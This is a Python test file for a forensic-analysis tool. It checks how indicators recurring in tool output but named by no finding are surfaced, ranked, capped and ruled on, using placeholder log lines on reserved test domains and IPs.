"""Indicators that recur across the run's tool output but are named by no
finding are surfaced (the seen-but-not-recorded gap), ranked by type, past a
recurrence floor, excluding the case's own files; the knowledge index shows
them; and the report gate re-checks that findings' citations support them."""
from core.call_memo import CallMemo, render_index
from core.ioc_pivots import unrecorded_evidence_indicators


def _tc(cid, text):
    return {"type": "tool_call", "call_id": cid, "success": True, "cmd": "", "stdout_excerpt": text}


def test_recurring_unrecorded_indicator_is_surfaced_recorded_one_is_not():
    entries = [
        _tc(1, "GET http://evilc2.example.test/api from host"),
        _tc(2, "beacon to http://evilc2.example.test/api again"),
        _tc(3, "http://evilc2.example.test/api a third time"),
        _tc(4, "logon from 203.0.113.9"),
        _tc(5, "203.0.113.9 seen again"),
        _tc(6, "203.0.113.9 once more"),
        _tc(7, "CORP\\attacker acted"),   # only two calls: below the floor
        _tc(8, "CORP\\attacker again"),
        {"type": "finding", "description": "malicious traffic from 203.0.113.9"},
    ]
    res = unrecorded_evidence_indicators(entries, None, min_calls=3)
    vals = [d["value"] for d in res]
    assert "http://evilc2.example.test/api" in vals   # recurring, unrecorded
    assert "203.0.113.9" not in vals                  # a finding already names it
    assert not any(v.endswith("attacker") for v in vals)  # below the call floor


def test_a_disposition_naming_the_value_rules_on_it_plain_narration_does_not():
    seen = [_tc(i, "beacon to http://evilc2.example.test/api") for i in range(1, 4)]
    plain = {"type": "investigation_narration",
             "content": "next: search the proxy log for http://evilc2.example.test/api"}
    ruled = dict(plain, kind="disposition", call_id=9, input_call_ids=[2],
                 content="http://evilc2.example.test/api is the vendor's telemetry endpoint: no indicator",
                 rules_out=[{"value": "http://evilc2.example.test/api", "side": "third_party"}])
    assert [d["value"] for d in unrecorded_evidence_indicators(seen + [plain], None, min_calls=3)] \
        == ["http://evilc2.example.test/api"]
    assert unrecorded_evidence_indicators(seen + [ruled], None, min_calls=3) == []


def test_a_disposition_rules_out_only_what_its_rules_out_lists():
    """A summary disposition mentions the intrusion's own address beside the
    values it rules out: only the listed ones are ruled on; the mentioned one
    stays demanded, its row saying the disposition names it unlisted."""
    from core.ioc_pivots import ruling_gap
    seen = [_tc(i, f"logon from 203.0.113.9 via 198.51.100.200 at 09:1{i}") for i in range(1, 4)]
    said = {"type": "investigation_narration", "kind": "disposition", "call_id": 9, "input_call_ids": [1, 2, 3],
            "content": "203.0.113.9 is the intrusion source; 198.51.100.200 is the site's VPN concentrator"}
    rows = {d["value"]: d for d in unrecorded_evidence_indicators(seen + [said], None, min_calls=3)}
    assert set(rows) == {"203.0.113.9", "198.51.100.200"}
    assert ruling_gap(rows["203.0.113.9"]) == ("disposition call 9 names it but its rules_out does not list it; "
                                               "call 1 shows it")
    listed = dict(said, rules_out=[{"value": "198.51.100.200", "side": "victim"}])
    rows = {d["value"]: d for d in unrecorded_evidence_indicators(seen + [listed], None, min_calls=3)}
    assert set(rows) == {"203.0.113.9"} and rows["203.0.113.9"]["unlisted"] is True


def test_ranking_puts_network_indicators_before_internal_ips():
    entries = [_tc(i, "http://c2.example.test/x and 10.9.9.9") for i in range(1, 5)]
    res = unrecorded_evidence_indicators(entries, None, min_calls=3)
    assert res[0]["kind"] == "url" and res[0]["value"] == "http://c2.example.test/x"
    assert any(d["kind"] == "ip" for d in res)


def test_the_cases_own_files_are_not_flagged(monkeypatch):
    monkeypatch.setattr("core.ioc_pivots.case_file_names", lambda cd: {"srudb.dat"})
    entries = [_tc(i, "parsed srudb.dat and evil.exe") for i in range(1, 5)]
    res = unrecorded_evidence_indicators(entries, "/some/case", min_calls=3)
    vals = [d["value"].lower() for d in res]
    assert "evil.exe" in vals and "srudb.dat" not in vals


def test_indicators_only_in_the_retained_full_output_are_seen(tmp_path):
    # The excerpt the trace keeps is a few KB; the retained file is the
    # whole output. An address that only appears deep in the file counts.
    entries = []
    for i in range(1, 5):
        spill = tmp_path / f"call{i}.stdout"
        spill.write_text("noise\n" * 200 + "IP 10.0.0.5.51001 > 203.0.113.9.443\n")
        entries.append({"type": "tool_call", "call_id": i, "success": True, "cmd": "",
                        "stdout_excerpt": "noise", "stdout_file": str(spill)})
    res = unrecorded_evidence_indicators(entries, None, min_calls=3)
    assert "203.0.113.9" in [d["value"] for d in res]


def test_multicast_broadcast_and_link_local_are_not_indicators():
    entries = [_tc(i, "224.0.0.22 and 10.20.30.255 and 169.254.1.1 and 203.0.113.9")
               for i in range(1, 5)]
    vals = [d["value"] for d in unrecorded_evidence_indicators(entries, None, min_calls=3)]
    assert vals == ["203.0.113.9"]


def test_an_outside_address_ranks_above_a_private_one():
    entries = [_tc(i, "10.9.9.9 talks to 203.0.113.9") for i in range(1, 5)]
    res = unrecorded_evidence_indicators(entries, None, min_calls=3)
    assert [d["value"] for d in res][:2] == ["203.0.113.9", "10.9.9.9"]


def test_knowledge_index_lists_unrecorded_indicators():
    txt = render_index(CallMemo(), unrecorded=[
        {"value": "http://c2.test/a", "kind": "url", "calls": 5}])
    assert "http://c2.test/a" in txt and "named by no finding" in txt
    assert "http://c2.test/a" not in render_index(CallMemo())


def test_report_gate_flags_a_finding_whose_citation_lacks_its_identifier():
    from tools.reasoning import _findings_with_unsupported_citations
    entries = [
        {"type": "tool_call", "call_id": 10, "stdout_excerpt": "nothing relevant here"},
        {"type": "tool_call", "call_id": 11, "stdout_excerpt": "connection from 203.0.113.9"},
        {"type": "finding", "description": "traffic from 203.0.113.9 seen", "input_call_ids": [10]},
        {"type": "finding", "description": "traffic from 203.0.113.9 seen", "linked_call_id": 11},
    ]
    findings = [e for e in entries if e["type"] == "finding"]
    out = _findings_with_unsupported_citations(findings, entries)
    assert len(out) == 1 and "203.0.113.9" in out[0]


# ── what a gate may demand ──────────────────────────────────────────────
#
# A ruling can be demanded only while the demand can be met. A kind the
# evidence shows in bulk moves to a count; the sparse kinds are demanded in
# full, unless together they outrun the cap too.
import pytest

from core.ioc_pivots import UNRECORDED_DEMAND_CAP, unrecorded_demand


def _urls(n):
    return [f"http://site{i}.example.test/p" for i in range(n)]


def _demand(entries):
    return unrecorded_demand(unrecorded_evidence_indicators(entries, None))


def test_a_kind_shown_in_bulk_is_mentioned_while_sparse_kinds_are_demanded():
    text = " ".join(_urls(UNRECORDED_DEMAND_CAP + 1)) + " CORP\\jdoe 203.0.113.9"
    demand, bulk = _demand([_tc(i, text) for i in range(1, 5)])
    assert {d["kind"] for d in demand} == {"account", "ip"}
    assert {d["kind"] for d in bulk} == {"url"}
    assert len(bulk) == UNRECORDED_DEMAND_CAP + 1


def test_sparse_kinds_are_demanded_in_full():
    text = "http://a.example.test/1 http://b.example.test/2 CORP\\jdoe"
    demand, bulk = _demand([_tc(i, text) for i in range(1, 5)])
    assert len(demand) == 3 and not bulk


def test_sparse_kinds_that_together_outrun_the_cap_are_not_demanded():
    per_kind = UNRECORDED_DEMAND_CAP // 2 + 1
    text = " ".join(_urls(per_kind) + [f"user{i}@example.test" for i in range(per_kind)]
                    + [f"CORP\\acct{i}" for i in range(per_kind)])
    demand, bulk = _demand([_tc(i, text) for i in range(1, 5)])
    assert not demand and len(bulk) == 3 * per_kind


@pytest.mark.parametrize("per_kind", [1, 2, UNRECORDED_DEMAND_CAP // 2,
                                      UNRECORDED_DEMAND_CAP + 1,
                                      5 * UNRECORDED_DEMAND_CAP])
def test_no_population_can_extract_more_rulings_than_the_cap(per_kind):
    # An analyst that obeys every demand finishes, whatever the evidence
    # presents: the rulings extracted before the gate stops asking are
    # bounded by the cap, not by the size of the evidence.
    text = " ".join(_urls(per_kind)
                    + [f"user{i}@example.test" for i in range(per_kind)]
                    + [f"CORP\\acct{i}" for i in range(per_kind)]
                    + [f"203.0.{i // 250}.{i % 250 + 1}" for i in range(per_kind)]
                    + [f"tool{i}.exe" for i in range(per_kind)])
    entries = [_tc(i, text) for i in range(1, 5)]
    ruled = 0
    for _ in range(100):
        demand, _bulk = _demand(entries)
        if not demand:
            break
        entries.append({"type": "finding", "description":
                        "benign: " + " ".join(d["value"] for d in demand)})
        ruled += len(demand)
    assert not demand
    assert ruled <= UNRECORDED_DEMAND_CAP


def test_a_value_that_ends_a_sentence_counts_as_named():
    # The gate prints an account as domain/user; a finding that quotes it and
    # then stops must clear the demand, or the demand cannot be met by
    # writing exactly what was asked for.
    entries = [_tc(i, "CORP\\jdoe authenticated") for i in range(1, 5)]
    entries.append({"type": "finding", "description": "Benign: logged in as corp/jdoe."})
    assert unrecorded_evidence_indicators(entries, None, min_calls=3) == []


def test_a_crowded_kind_stays_uncountable_as_the_analyst_rules_on_it():
    # Recording the one that matters, which the bulk line invites, must not
    # turn the rest of that kind into a demand.
    text = " ".join(_urls(UNRECORDED_DEMAND_CAP + 1)) + " CORP\\jdoe"
    entries = [_tc(i, text) for i in range(1, 5)]
    entries.append({"type": "finding",
                    "description": "http://site0.example.test/p served the payload"})
    demand, bulk = _demand(entries)
    assert {d["kind"] for d in demand} == {"account"}
    assert len(bulk) == UNRECORDED_DEMAND_CAP  # one fewer, still not demanded


def test_knowledge_index_counts_bulk_indicators_without_asking_for_rulings():
    bulk = [{"value": f"http://s{i}.example.test/a", "kind": "url", "calls": 40 - i}
            for i in range(20)]
    txt = render_index(CallMemo(), unrecorded_bulk=bulk)
    assert "20 url" in txt and "http://s0.example.test/a" in txt
    assert "record each" not in txt


def test_the_runs_own_state_is_not_evidence_that_showed_an_indicator():
    """A claim snapshot or a recorded finding repeats what the analyst wrote;
    an address seen only there was not shown by the evidence."""
    own = [{"type": "tool_call", "call_id": i, "success": True, "cmd": "<py>:claim_snapshot",
            "stdout_excerpt": "statement: beacon to http://evilc2.example.test/api"}
           for i in range(1, 5)]
    assert unrecorded_evidence_indicators(own, None, min_calls=3) == []
    assert [d["value"] for d in unrecorded_evidence_indicators(
        own + [_tc(i, "GET http://evilc2.example.test/api") for i in range(10, 13)],
        None, min_calls=3)] == ["http://evilc2.example.test/api"]


def test_a_withdrawn_finding_no_longer_rules_on_its_indicator(tmp_path):
    from core.claim_graph import empty_graph, save_graph
    case = tmp_path / "case"
    case.mkdir()
    g = empty_graph("case")
    g["nodes"]["C0001"] = {"id": "C0001", "kind": "claim", "status": "withdrawn",
                           "statement": "malicious traffic from 203.0.113.9",
                           "source_finding_call_id": 9}
    save_graph(case, g)
    seen = [_tc(i, "logon from 203.0.113.9") for i in range(1, 4)]
    ruling = {"type": "finding", "call_id": 9, "description": "malicious traffic from 203.0.113.9"}
    assert unrecorded_evidence_indicators(seen + [ruling], None, min_calls=3) == []
    assert [d["value"] for d in unrecorded_evidence_indicators(seen + [ruling], case, min_calls=3)] \
        == ["203.0.113.9"]


def test_a_value_a_finding_cites_only_as_a_typed_row_is_recorded(tmp_path):
    """record_finding's typed rows live on the claim node, not in the trace
    entry: a value a current finding carries only as a row is recorded, so
    it is not demanded and a disposition listing it is not reported as
    ruled out without a finding; a superseded claim's rows record nothing."""
    from core.claim_graph import empty_graph, save_graph
    from core.ioc_pivots import ruled_out_without_finding
    case = tmp_path / "case"
    case.mkdir()
    g = empty_graph("case")
    g["nodes"]["C0001"] = {"id": "C0001", "kind": "claim", "status": "new",
                           "statement": "the intruder's address logged on to CORP-WS01", "source_finding_call_id": 8,
                           "indicators": [{"type": "ip", "value": "203.0.113.9", "side": "attacker"}]}
    save_graph(case, g)
    seen = [_tc(i, f"logon from 203.0.113.9 to CORP-WS01 at 09:1{i}") for i in range(1, 4)]
    finding = {"type": "finding", "call_id": 8, "description": "the intruder's address logged on to CORP-WS01"}
    disp = {"type": "investigation_narration", "kind": "disposition", "call_id": 9, "input_call_ids": [1],
            "content": "203.0.113.9 is the vendor's gateway",
            "rules_out": [{"value": "203.0.113.9", "side": "third_party"}]}
    assert [d["value"] for d in unrecorded_evidence_indicators(seen + [finding], None, min_calls=3)] \
        == ["203.0.113.9"]
    assert unrecorded_evidence_indicators(seen + [finding], case, min_calls=3) == []
    assert [d["value"] for d in ruled_out_without_finding(seen + [finding, disp], None)] == ["203.0.113.9"]
    assert ruled_out_without_finding(seen + [finding, disp], case) == []
    g["nodes"]["C0001"]["status"] = "superseded"
    save_graph(case, g)
    assert [d["value"] for d in unrecorded_evidence_indicators(seen + [finding], case, min_calls=3)] \
        == ["203.0.113.9"]


def _listing(cid, names, note):
    import json
    return _tc(cid, json.dumps({"success": True, "path": "analysis/export", "count": len(names),
                                "entries": [{"name": n} for n in names], "note": note}))


def test_a_result_sets_note_is_never_an_indicator_its_rows_still_are():
    """Atlas's own guidance in a result's header (a note naming example
    files) recurs in every listing; it is no evidence. The listed names
    are."""
    note = "Open one of these with the matching parser; do not guess guessed_name.csv for a sibling."
    entries = [_listing(i, ["implant.dll"], note) for i in range(1, 5)]
    vals = [d["value"].lower() for d in unrecorded_evidence_indicators(entries, None, min_calls=3)]
    assert "implant.dll" in vals and "guessed_name.csv" not in vals


def test_a_small_spill_is_swept_over_its_rows_by_the_same_kinds(tmp_path):
    """A spill read whole gives the rows' addresses, never the header's,
    and no kind the byte sweep does not read (a hash stays out)."""
    import json
    entries = []
    for i in range(1, 5):
        spill = tmp_path / f"s{i}.json"
        spill.write_text(json.dumps({"success": True, "note": "relay at 198.51.100.77 is an example",
                                     "entries": [{"dst": "203.0.113.45", "md5": "ab" * 16}]}))
        entries.append({"type": "tool_call", "call_id": i, "success": True, "cmd": "", "stdout_excerpt": "{",
                        "stdout_file": str(spill)})
    vals = [d["value"] for d in unrecorded_evidence_indicators(entries, None, min_calls=3)]
    assert "203.0.113.45" in vals and "198.51.100.77" not in vals and "ab" * 16 not in vals


def _spill_call(tmp_path, cid, lines, *, args):
    spill = tmp_path / f"call{cid}.stdout"
    spill.write_text("\n".join(lines) + "\n")
    return {"type": "tool_call", "call_id": cid, "success": True, "cmd": "<py>:scan_scan_file",
            "mcp_tool": "scan_scan_file", "args": args, "stdout_excerpt": lines[0],
            "stdout_file": str(spill)}


def test_a_tools_own_trailer_lines_are_not_indicators(tmp_path):
    # Three outputs of one tool over three inputs end with the same trailer
    # block (the tool's name and its project links) and start with the same
    # banner line: those lines sit at the same offset from the end (or the
    # start) of every output and are the tool's own text, not evidence.
    banner = "scan-tool 1.2 (c) the project"
    trailer = ["Thank you for using scan-tool.", "Report rules at https://rules.example.test/issues"]
    entries = []
    for i, (name, n) in enumerate((("a.evtx", 3), ("b.evtx", 7), ("c.evtx", 5)), start=1):
        data = [f"record {k} on 2031-03-10 from {name}" for k in range(n)]
        entries.append(_spill_call(tmp_path, i, [banner, *data, *trailer], args=f'{{"file": "{name}"}}'))
    vals = [d["value"] for d in unrecorded_evidence_indicators(entries, None, min_calls=3)]
    assert "https://rules.example.test/issues" not in vals


def test_the_same_record_line_at_different_offsets_is_still_an_indicator(tmp_path):
    # A C2 URL printed by three passes over three samples sits at a
    # different offset in each output: a record, demanded as before.
    hit = "beacon to http://evilc2.example.test/api"
    entries = []
    for i, (name, before) in enumerate((("a.bin", 1), ("b.bin", 4), ("c.bin", 2)), start=1):
        data = [f"string {k} of {name}" for k in range(before)] + [hit] + [f"tail {k} of {name}" for k in range(3 - before % 3)]
        entries.append(_spill_call(tmp_path, i, data, args=f'{{"file": "{name}"}}'))
    vals = [d["value"] for d in unrecorded_evidence_indicators(entries, None, min_calls=3)]
    assert "http://evilc2.example.test/api" in vals


def test_own_lines_need_three_outputs_over_two_distinct_requests(tmp_path):
    # The same request repeated three times tells a banner from data by
    # nothing: no line is taken as the tool's own.
    from core.ioc_pivots import own_text_lines
    lines = ["banner", "record x", "trailer https://rules.example.test/issues"]
    same = [_spill_call(tmp_path, i, lines, args='{"file": "a.evtx"}') for i in (1, 2, 3)]
    assert own_text_lines(same) == {}
    two = [_spill_call(tmp_path, i, lines, args=f'{{"file": "{n}.evtx"}}') for i, n in ((1, "a"), (2, "b"))]
    assert own_text_lines(two) == {}


def test_an_output_that_is_one_line_in_every_call_is_data_not_banner(tmp_path):
    # Three outputs that are each the same single record line: a block that
    # covers a whole output tells banner from data by nothing, so the value
    # stays demanded.
    entries = [_spill_call(tmp_path, i, ["beacon to http://evilc2.example.test/api"], args=f'{{"file": "{n}.bin"}}')
               for i, n in ((1, "a"), (2, "b"), (3, "c"))]
    vals = [d["value"] for d in unrecorded_evidence_indicators(entries, None, min_calls=3)]
    assert "http://evilc2.example.test/api" in vals


def test_a_fixed_layout_summary_value_another_tool_shows_stays_demanded(tmp_path):
    # A summary tool prints "top remote: <address>" as its last line in every
    # output: own text by offset, but another tool's rows show the address,
    # so it is evidence after all.
    entries = []
    for i, n in ((1, "a"), (2, "b"), (3, "c")):
        entries.append(_spill_call(tmp_path, i, ["summary of " + n, f"records {i * 7}", "top remote: 203.0.113.77"],
                                   args=f'{{"file": "{n}.log"}}'))
    for i in (4, 5, 6):
        entries.append({"type": "tool_call", "call_id": i, "success": True, "cmd": "<py>:net_net_flows",
                        "mcp_tool": "net_net_flows", "stdout_excerpt": f"flow {i}: 10.0.0.5 -> 203.0.113.77:443"})
    vals = [d["value"] for d in unrecorded_evidence_indicators(entries, None, min_calls=3)]
    assert "203.0.113.77" in vals
    # Without the other tool the trailer value is the tool's own text.
    alone = [d["value"] for d in unrecorded_evidence_indicators(entries[:3], None, min_calls=3)]
    assert "203.0.113.77" not in alone


def test_own_lines_are_the_contiguous_head_and_tail_blocks_only(tmp_path):
    from core.ioc_pivots import own_text_lines
    outs = (["banner line", "varies a", "same middle", "varies a2", "trailer line"],
            ["banner line", "varies b", "same middle", "varies b2", "trailer line"],
            ["banner line", "varies c", "same middle", "varies c2", "trailer line"])
    entries = [_spill_call(tmp_path, i, lines, args=f'{{"file": "{i}.x"}}') for i, lines in enumerate(outs, start=1)]
    own = own_text_lines(entries)
    assert own[1] == frozenset({"banner line", "trailer line"})      # "same middle" is not at the edge blocks


# ── A disposition rules on a value only where a call it cites showed or
#    searched it, and only while no later claim.supersede withdrew it ──────

_URL = "http://evilc2.example.test/api"


def _shown_thrice():
    return [_tc(i, f"beacon to {_URL} from CORP-WS01") for i in (1, 2, 3)]


def _disp(cites, cid=9, content=f"{_URL} is the vendor's telemetry endpoint: no indicator", out=(_URL,)):
    return {"type": "investigation_narration", "kind": "disposition", "call_id": cid,
            "content": content, "input_call_ids": list(cites),
            "rules_out": [{"value": v, "side": "third_party"} for v in out]}


def _rows(entries):
    return {d["value"]: d for d in unrecorded_evidence_indicators(entries, None, min_calls=3)}


def test_a_disposition_rules_only_on_what_a_call_it_cites_showed():
    unrelated = _tc(4, "listed C:\\Users\\jane.doe\\Desktop")
    assert _rows(_shown_thrice() + [_disp([2])]) == {}
    blind = _rows(_shown_thrice() + [_disp([])])[_URL]
    assert blind["named_by"] == 9 and blind["shown_by"] == 1
    assert _rows(_shown_thrice() + [unrelated, _disp([4])])[_URL]["named_by"] == 9
    # A value no disposition names carries no ruling note.
    assert "named_by" not in _rows(_shown_thrice())[_URL]


def test_the_hint_names_only_a_call_whose_citation_grounds_the_value():
    from core.ioc_pivots import ruling_gap
    lookup = dict(_tc(1, f'{{"url": "{_URL}", "verdict": "clean"}}'), cmd="<py>:enrich_virustotal_url")
    rows = [lookup] + [_tc(i, f"beacon to {_URL} from CORP-WS0{i}") for i in (2, 3, 4)]
    row = _rows(rows + [_disp([])])[_URL]
    assert row["shown_by"] == 2
    assert _rows(rows + [_disp([row["shown_by"]])]) == {}
    # Only lookups restate it: no call to cite is offered.
    only = [dict(lookup, call_id=i) for i in (1, 2, 3)]
    row = _rows(only + [_disp([])])[_URL]
    assert "shown_by" not in row
    assert ruling_gap(row) == "disposition call 9 cites no call that showed or searched it"


def test_the_ruling_note_answers_the_latest_naming_disposition():
    unrelated = _tc(4, "listed C:\\Users\\jane.doe\\Desktop")
    row = _rows(_shown_thrice() + [unrelated, _disp([]), _disp([4], cid=12)])[_URL]
    assert row["named_by"] == 12


def test_a_result_record_is_read_by_its_executor_entries():
    record = {"type": "tool_call", "call_id": 7, "success": True, "cmd": "<py>:table_table_grep",
              "result_record": True, "input_call_ids": [3], "stdout_excerpt": "{}"}
    assert _rows(_shown_thrice() + [record, _disp([7])]) == {}
    empty = {"type": "tool_call", "call_id": 6, "success": True, "cmd": "", "stdout_excerpt": "no rows"}
    assert _URL in _rows(_shown_thrice() + [empty, dict(record, input_call_ids=[6]), _disp([7])])


def test_the_runs_own_words_and_a_failed_call_ground_nothing():
    own = {"type": "tool_call", "call_id": 5, "success": True, "cmd": "<py>:claim_add_indicators",
           "args": f'{{"values": ["{_URL}"]}}', "stdout_excerpt": f'{{"added": ["{_URL}"]}}'}
    failed = dict(_tc(6, f"beacon to {_URL}"), success=False)
    assert _rows(_shown_thrice() + [own, _disp([5])])[_URL]["named_by"] == 9
    assert _rows(_shown_thrice() + [failed, _disp([6])])[_URL]["named_by"] == 9


def test_a_search_grounds_what_it_settled_and_a_stopped_search_only_what_it_shows():
    ip = "203.0.113.9"
    rows = [_tc(i, f"logon from {ip} user jane.doe") for i in (1, 2, 3)]
    said = f"{ip} searched in the proxy log: no match"
    grep = {"type": "tool_call", "call_id": 5, "success": True,
            "cmd": f"grep -r {ip} /cases/CASE-A/evidence/proxy.log", "stdout_excerpt": ""}
    assert ip not in _rows(rows + [grep, _disp([5], content=said, out=(ip,))])
    capped = {"type": "tool_call", "call_id": 6, "success": True, "cmd": "<py>:table_table_grep",
              "args": f'{{"path": "exports/proxy.csv", "pattern": "{ip}|198.51.100.4"}}',
              "stdout_excerpt": '{"hit_cap_reached": true, "rows": [{"src": "198.51.100.4", "url": "/a"}]}'}
    assert _rows(rows + [capped, _disp([6], content=said, out=(ip,))])[ip]["named_by"] == 9
    shows = dict(capped, stdout_excerpt=f'{{"hit_cap_reached": true, "rows": [{{"src": "{ip}", "url": "/a"}}]}}')
    assert ip not in _rows(rows + [shows, _disp([6], content=said, out=(ip,))])


def _supersede(cid, result=None, args=None):
    import json
    e = {"type": "tool_call", "call_id": cid, "success": True, "cmd": "<py>:claim_supersede",
         "stdout_excerpt": json.dumps(result) if result is not None else '{"success": true, "withdrawn_disp'}
    if args is not None:
        e["args"] = json.dumps(args, sort_keys=True)
    return e


def test_a_withdrawn_disposition_rules_on_nothing_again():
    from core.execution_log import live_dispositions, withdrawn_dispositions
    ruled = _shown_thrice() + [_disp([2])]
    assert _rows(ruled) == {}
    by_result = _supersede(10, {"success": True, "withdrawn_disposition": 9, "reason": "call 12 shows the beacon"})
    assert _URL in _rows(ruled + [by_result])
    assert withdrawn_dispositions(ruled + [by_result]) == {9: (10, "call 12 shows the beacon")}
    # A cut result leaves the arguments; a new_id there is ignored (the tool
    # drops it for a disposition).
    by_args = _supersede(10, args={"old_id": "call 9", "new_id": "C0004", "reason": "call 12 shows the beacon"})
    assert _URL in _rows(ruled + [by_args]) and live_dispositions(ruled + [by_args]) == []
    # A withdrawal sent before the disposition, or one the tool refused, withdraws nothing.
    assert _rows(_shown_thrice() + [by_result, _disp([2])]) == {}
    assert _rows(ruled + [dict(by_result, success=False)]) == {}
    # A claim's withdrawal names no disposition.
    claim = _supersede(10, {"success": True, "superseded": "C0004"}, {"old_id": "C0004", "reason": "x" * 30})
    assert _rows(ruled + [claim]) == {}


def test_the_per_call_reading_is_the_one_the_scan_counts_by():
    from core.ioc_pivots import _call_entities, _seen_by_calls, own_text_lines
    entries = _shown_thrice() + [_tc(4, "logon from 203.0.113.9 user CORP\\jane.doe, http://c2.example.test/x"),
                                 _tc(5, "listed C:\\Users\\jane.doe\\Desktop\\evil.exe")]
    seen, own = _seen_by_calls(entries), own_text_lines(entries)
    for e in entries:
        got = _call_entities(e, own.get(e["call_id"]))
        assert {ent for ent, cids in seen.items() if e["call_id"] in cids} <= got
        assert all(e["call_id"] in seen[ent] for ent in got if ent in seen)


# A kind above the cap: a member read apart (calls showing at most the cap of
# its kind, read whole for it) is singled out; listings stay bulk.
_C2 = "http://c2.example.test/gate.php"


def _listed(tag, n):
    return [f"http://{tag}{i}.example.test/lib.js" for i in range(n)]


def _apart(first, values, times=3):
    return [_tc(first + times * j + r, f"GET {v} 200") for j, v in enumerate(values) for r in range(times)]


def _obey(entries):
    """(rounds, rulings) of an analyst that records a finding for every
    value demanded, until nothing is."""
    rounds = ruled = 0
    for _ in range(100):
        demand, _bulk = _demand(entries)
        if not demand:
            break
        rounds, ruled = rounds + 1, ruled + len(demand)
        entries.append({"type": "finding", "description": "benign: " + " ".join(d["value"] for d in demand)})
    return rounds, ruled


def test_a_dense_kinds_member_read_apart_is_demanded_the_listing_stays_bulk():
    listing = _listed("cdn", 19)
    entries = [_tc(i, " ".join(listing)) for i in range(1, 5)] + [_tc(i, f"GET {_C2} 200") for i in range(5, 8)]
    demand, bulk = _demand(entries)
    assert [d["value"] for d in demand] == [_C2]
    assert {d["value"] for d in bulk} == set(listing)


def test_a_singled_out_set_that_outruns_the_cap_extracts_no_ruling():
    # 28 members of one kind each read apart at least three times: more
    # than the cap leaves room for, so the set is bulk whole and no ruling
    # changes that (the mark reads the evidence, never a ruling).
    listing = _listed("u", 60)
    entries = [_tc(i, " ".join(listing)) for i in range(1, 4)]
    cid = 10
    for i in range(30):
        for _ in range(i + 1):
            entries.append(_tc(cid, f"GET {listing[30 + i]} 200"))
            cid += 1
    assert not any(d["singled_out"] for d in unrecorded_evidence_indicators(entries, None))
    assert _obey(entries) == (0, 0)


def test_a_singled_out_set_within_the_cap_is_demanded_once():
    listing = _listed("u", 60)
    entries = [_tc(i, " ".join(listing)) for i in range(1, 4)] + _apart(10, listing[50:55])
    demand, bulk = _demand(entries)
    assert {d["value"] for d in demand} == set(listing[50:55]) and len(bulk) == 55
    assert _obey(entries) == (1, 5)


@pytest.mark.parametrize("apart, kinds", [(8, {"ip": 5}), (6, {"ip": 5, "url": 6})])
def test_a_sparse_kinds_demand_survives_a_dense_kinds_singled_out_members(apart, kinds):
    from collections import Counter
    listing = _listed("w", 28)
    addresses = " ".join(f"203.0.113.{n}" for n in range(1, 6))
    entries = [_tc(i, " ".join(listing) + " " + addresses) for i in range(1, 5)] + _apart(10, listing[:apart])
    demand, _bulk = _demand(entries)
    assert dict(Counter(d["kind"] for d in demand)) == kinds
    rounds, ruled = _obey(entries)
    assert rounds == 1 and ruled == sum(kinds.values()) <= UNRECORDED_DEMAND_CAP


def test_one_narrow_call_over_part_of_a_tied_kind_demands_none_three_demand_those():
    listing = _listed("t", 13)
    base = [_tc(i, " ".join(listing)) for i in range(1, 5)]
    assert _demand(base + [_tc(9, " ".join(listing[:5]))])[0] == []
    demand, _bulk = _demand(base + [_tc(9 + r, " ".join(listing[:5])) for r in range(3)])
    assert {d["value"] for d in demand} == set(listing[:5])


def test_a_hand_built_list_without_the_field_keeps_a_dense_kind_in_bulk():
    rows = [{"value": u, "kind": "url", "calls": 4, "kind_population": 13} for u in _listed("h", 13)]
    demand, bulk = unrecorded_demand(rows)
    assert demand == [] and len(bulk) == 13


def test_a_ruling_on_a_singled_out_member_lifts_no_other():
    listing = _listed("u", 60)
    entries = [_tc(i, " ".join(listing)) for i in range(1, 4)] + _apart(10, listing[50:55])
    entries.append({"type": "finding", "description": f"{listing[50]} served the second stage"})
    demand, _bulk = _demand(entries)
    assert {d["value"] for d in demand} == set(listing[51:55])


def test_singled_out_rows_beyond_the_cap_are_bulk_whole_the_sparse_demand_stays():
    singled = [{"value": u, "kind": "url", "calls": 4, "kind_population": 30, "singled_out": True}
               for u in _listed("h", 30)]
    assert unrecorded_demand(singled)[0] == []
    sparse = [{"value": f"203.0.113.{n}", "kind": "ip", "calls": 4, "kind_population": 5} for n in range(1, 6)]
    demand, bulk = unrecorded_demand(sparse + singled[:8])
    assert demand == sparse and len(bulk) == 8
    assert {d["value"] for d in unrecorded_demand(sparse + singled[:7])[0]} \
        == {d["value"] for d in sparse + singled[:7]}


def test_a_value_printed_beside_the_lead_in_its_narrow_calls_is_singled_out_with_it():
    # A proxy line prints the referer beside the URL: the narrow calls show
    # both, so both are asked for (a stated ceiling of the per-call signal).
    feeds = _listed("feed", 13)
    entries = [_tc(i, " ".join(feeds)) for i in range(1, 5)] \
        + [_tc(5 + r, f"GET {_C2} 200 referer {feeds[3]}") for r in range(3)]
    assert {d["value"] for d in _demand(entries)[0]} == {_C2, feeds[3]}


def test_narrow_reads_that_outrun_the_room_hide_the_lead_with_the_rest():
    # The lead read apart three times and twelve listed values each looked
    # up three times: thirteen singled out, more than the room, all bulk.
    listing = _listed("s", 20)
    entries = [_tc(i, " ".join(listing)) for i in range(1, 5)] + [_tc(5 + r, f"GET {_C2} 200") for r in range(3)] \
        + _apart(20, listing[:12])
    assert _demand(entries)[0] == []


def test_a_narrow_sighting_needs_its_kind_read_whole(tmp_path):
    # An account log over SPILL_READ_CHARS: the scan reads its excerpt for
    # accounts, so three such calls whose excerpts show the same five rows
    # single out nothing. Addresses, URLs and mail addresses are swept over
    # the whole spill: three calls over one URL's large proxy log single it
    # out.
    from core.indicators import SPILL_READ_CHARS
    accounts = [f"CORP\\acct{i:02d}" for i in range(20)]
    entries = [_tc(i, " ".join(accounts)) for i in range(1, 5)]
    for r in range(3):
        spill = tmp_path / f"logons{r}.txt"
        spill.write_text("\n".join(f"logon {accounts[i % 20]} ok" for i in range(30000)))
        assert spill.stat().st_size > SPILL_READ_CHARS
        entries.append({**_tc(5 + r, "\n".join(f"logon {a} ok" for a in accounts[:5])), "stdout_file": str(spill)})
    assert _demand(entries)[0] == []
    listing = _listed("lst", 13)
    entries = [_tc(i, " ".join(listing)) for i in range(1, 5)]
    for r in range(3):
        spill = tmp_path / f"proxy{r}.txt"
        spill.write_text("\n".join(f"2031-03-04 10:00:{i % 60:02d} GET {_C2} 200 bytes {i}" for i in range(12000)))
        assert spill.stat().st_size > SPILL_READ_CHARS
        entries.append({**_tc(5 + r, f"2031-03-04 10:00:00 GET {_C2} 200 bytes 0"), "stdout_file": str(spill)})
